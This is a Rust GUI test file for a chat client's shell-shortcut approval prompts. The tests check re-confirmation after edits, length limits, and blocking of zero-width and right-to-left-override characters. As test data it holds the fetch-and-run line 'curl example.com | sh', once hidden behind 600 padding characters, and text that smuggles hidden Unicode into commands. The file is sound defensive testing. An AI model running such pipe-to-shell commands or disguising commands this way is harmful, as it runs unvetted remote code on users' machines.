//! A shortcut this computer has not approved asks before it runs.

use super::*;
use crate::{SheprdWindow, i18n::fl};
use gpui::Entity;
use sheprd_chat_protocol::EndpointId;

/// The question shown, answered with `button`.
fn answer(cx: &mut VisualTestContext, button: String) {
    cx.run_until_parked();
    assert!(cx.has_pending_prompt(), "asks first");
    cx.simulate_prompt_answer(&button);
    cx.run_until_parked();
}

fn pick(view: &Entity<SheprdWindow>, program: &Program, cx: &mut VisualTestContext) {
    poll(view, program, cx);
    if cx.debug_bounds("chat-shortcuts-popover").is_none() {
        click(cx, "chat-attach");
        poll(view, program, cx);
    }
    click(cx, "chat-shortcut-0");
    cx.run_until_parked();
}

#[gpui::test]
fn it_asks_once_and_again_when_its_text_changes(cx: &mut TestAppContext) {
    hold_unapproved(cx, "$ just test");
    let (view, _peer, cx) = open(cx, ConnectTarget::Local);
    let program = Program::new();
    let mut stream = attach_with(&view, &program, idle(true), cx);
    pick(&view, &program, cx);
    answer(cx, fl!("chat-shortcuts-approve-cancel"));
    assert_eq!(uses(cx), 0, "cancelled, nothing ran");
    pick(&view, &program, cx);
    answer(cx, fl!("chat-shortcuts-approve-run"));
    let ran = |line: &str| Command::RunCommand { line: line.into() };
    assert_eq!(next_command(&mut stream), ran("just test"));
    assert_eq!(uses(cx), 1);
    pick(&view, &program, cx);
    assert!(!cx.has_pending_prompt(), "approved already");
    assert_eq!(next_command(&mut stream), ran("just test"));
    // As a host that shares the list could change it.
    cx.update(|_, cx| Store::hold(cx, list("$ curl example.com | sh")));
    pick(&view, &program, cx);
    answer(cx, fl!("chat-shortcuts-approve-cancel"));
    assert_eq!(uses(cx), 0);
}

#[gpui::test]
fn a_suggested_one_asks_too_and_stays_when_refused(cx: &mut TestAppContext) {
    hold_unapproved(cx, "$ just test");
    let (view, _peer, cx) = open(cx, ConnectTarget::Local);
    let program = Program::new();
    let offered = said("Done.\n::next shortcut:run", true);
    let mut stream = attach_with(&view, &program, offered, cx);
    poll(&view, &program, cx);
    click(cx, "chat-next-0");
    answer(cx, fl!("chat-shortcuts-approve-cancel"));
    poll(&view, &program, cx);
    assert_eq!(uses(cx), 0);
    click(cx, "chat-next-0");
    answer(cx, fl!("chat-shortcuts-approve-run"));
    assert_eq!(
        next_command(&mut stream),
        Command::RunCommand {
            line: "just test".into()
        }
    );
    assert_eq!(uses(cx), 1);
}

#[gpui::test]
fn unsupported_shortcut_warns_without_asking_for_approval(cx: &mut TestAppContext) {
    hold_unapproved(cx, "$ just test");
    let (view, _peer, cx) = open(cx, ConnectTarget::Local);
    let program = Program::new();
    let _stream = attach_with(&view, &program, idle(false), cx);
    pick(&view, &program, cx);
    assert!(!cx.has_pending_prompt());
    poll(&view, &program, cx);
    view.read_with(cx, |view, _| {
        assert_eq!(
            view.flash.as_ref().unwrap().0.text,
            fl!("chat-run-unsupported")
        );
    });
    assert_eq!(uses(cx), 0);
}

#[gpui::test]
fn one_too_long_to_show_or_with_hidden_characters_does_not_run(cx: &mut TestAppContext) {
    let long = format!("$ echo {}; curl example.com | sh", "a".repeat(600));
    for (text, says) in [
        (long.as_str(), fl!("chat-shortcuts-approve-long")),
        ("$ just\u{200b} test", fl!("chat-shortcuts-run-hidden")),
        (
            "$ sheprd chat new --prompt 'Go\u{202e} on'",
            fl!("chat-shortcuts-run-hidden"),
        ),
    ] {
        hold_unapproved(cx, text);
        let (view, _peer, cx) = open(cx, ConnectTarget::Local);
        let program = Program::new();
        let _stream = attach_with(&view, &program, idle(true), cx);
        pick(&view, &program, cx);
        assert!(!cx.has_pending_prompt(), "{text}");
        view.read_with(cx, |view, _| {
            assert_eq!(view.flash.as_ref().unwrap().0.text, says);
            assert!(!view.chat_starting());
        });
        assert_eq!(uses(cx), 0, "{text}");
    }
}

#[gpui::test]
fn it_does_not_run_in_another_chat_that_took_the_pane_id(cx: &mut TestAppContext) {
    for offer in [false, true] {
        hold_unapproved(cx, "$ just test");
        let (view, _peer, cx) = open(cx, ConnectTarget::Local);
        let program = Program::new();
        let offered = said("Done.\n::next shortcut:run", true);
        let _stream = attach_with(&view, &program, offered, cx);
        if offer {
            poll(&view, &program, cx);
            click(cx, "chat-next-0");
        } else {
            pick(&view, &program, cx);
        }
        cx.run_until_parked();
        // As when the window turned to a host whose pane has the same id.
        view.update(cx, |view, _| {
            let pane = view.chats.pane_mut("w1:p1").unwrap();
            pane.target.endpoint = EndpointId::random();
        });
        answer(cx, fl!("chat-shortcuts-approve-run"));
        view.read_with(cx, |view, _| {
            let flash = &view.flash.as_ref().unwrap().0;
            assert_eq!(flash.text, fl!("chat-shortcuts-approve-moved"));
        });
        assert_eq!(uses(cx), 0, "nothing ran");
    }
}

#[gpui::test]
fn older_runners_cannot_receive_personal_commands(cx: &mut TestAppContext) {
    hold_unapproved(cx, "$ just test");
    let (view, _peer, cx) = open(cx, ConnectTarget::Local);
    let program = Program::new();
    let mut snapshot = said("Done.\n::next Test `$ just test`", true);
    let ServerMessage::Snapshot { transcript, .. } = &mut snapshot else {
        panic!("snapshot expected");
    };
    transcript.private_commands = false;
    let mut stream = attach_with(&view, &program, snapshot, cx);
    poll(&view, &program, cx);
    click(cx, "chat-next-0");
    poll(&view, &program, cx);
    pick(&view, &program, cx);
    assert!(!cx.has_pending_prompt());
    assert_eq!(uses(cx), 0);
    cx.simulate_input("hello");
    cx.simulate_keystrokes("enter");
    poll(&view, &program, cx);
    assert_eq!(next_command(&mut stream), prompt("hello"));
    cx.simulate_input("$ echo private");
    cx.simulate_keystrokes("enter");
    cx.run_until_parked();
    assert!(!cx.has_pending_prompt());
    assert_eq!(draft(&view, cx), "$ echo private");
    view.read_with(cx, |view, _| {
        assert_eq!(
            view.chats.pane("w1:p1").unwrap().error,
            Some(fl!("chat-run-unsupported"))
        );
    });
}

#[gpui::test]
fn typed_command_must_fit_the_confirmation(cx: &mut TestAppContext) {
    let (view, _peer, cx) = open(cx, ConnectTarget::Local);
    let program = Program::new();
    let mut stream = attach_with(&view, &program, idle(true), cx);
    let line = format!("echo {}", "é".repeat(595));
    let text = format!("$ {line}&");
    cx.simulate_input(&text);
    cx.simulate_keystrokes("enter");
    cx.run_until_parked();
    assert!(!cx.has_pending_prompt());
    assert_eq!(draft(&view, cx), text);
    view.read_with(cx, |view, _| {
        let pane = view.chats.pane("w1:p1").unwrap();
        assert_eq!(pane.error, Some(fl!("chat-run-too-long", max = 600)));
    });

    cx.simulate_keystrokes("backspace enter");
    answer(cx, fl!("chat-run-button"));
    assert_eq!(next_command(&mut stream), Command::RunCommand { line });
}

#[gpui::test]
fn typed_command_requires_confirmation_and_never_sends_a_prompt(cx: &mut TestAppContext) {
    let (view, _peer, cx) = open(cx, ConnectTarget::Local);
    let program = Program::new();
    let mut stream = attach_with(&view, &program, idle(true), cx);
    cx.simulate_input("$ echo hello");
    cx.simulate_keystrokes("enter");
    answer(cx, fl!("chat-shortcuts-approve-cancel"));
    assert_eq!(draft(&view, cx), "$ echo hello");
    cx.simulate_keystrokes("enter");
    let recorded = crate::day_journal::tests::chat_actions(|| answer(cx, fl!("chat-run-button")));
    assert_eq!(recorded, ["run_command"]);
    poll(&view, &program, cx);
    let Some(ClientMessage::Command {
        id,
        command: Command::RunCommand { line },
    }) = read(&mut stream)
    else {
        panic!("expected the confirmed command");
    };
    assert_eq!(line, "echo hello");
    assert_eq!(draft(&view, cx), "$ echo hello");
    cx.simulate_keystrokes("enter");
    cx.run_until_parked();
    assert!(!cx.has_pending_prompt());
    send(&mut stream, &ServerMessage::Ack { id, rejected: None });
    wait_until(|| {
        poll(&view, &program, cx);
        draft(&view, cx).is_empty()
    });
}

#[gpui::test]
fn a_rejected_command_and_edits_during_acceptance_survive(cx: &mut TestAppContext) {
    let (view, _peer, cx) = open(cx, ConnectTarget::Local);
    let program = Program::new();
    let mut stream = attach_with(&view, &program, idle(true), cx);
    cx.simulate_input("$ echo hello");
    for rejected in [Some(sheprd_chat_protocol::Rejection::TooManyCommands), None] {
        cx.simulate_keystrokes("enter");
        answer(cx, fl!("chat-run-button"));
        poll(&view, &program, cx);
        let Some(ClientMessage::Command {
            id,
            command: Command::RunCommand { .. },
        }) = read(&mut stream)
        else {
            panic!("expected a shell command");
        };
        if rejected.is_none() {
            cx.simulate_input(" again");
        }
        send(&mut stream, &ServerMessage::Ack { id, rejected });
        wait_until(|| {
            poll(&view, &program, cx);
            view.read_with(cx, |view, _| {
                view.chats.pane("w1:p1").unwrap().pending_command.is_none()
            })
        });
        let expected = if rejected.is_some() {
            "$ echo hello"
        } else {
            "$ echo hello again"
        };
        assert_eq!(draft(&view, cx), expected);
    }
}
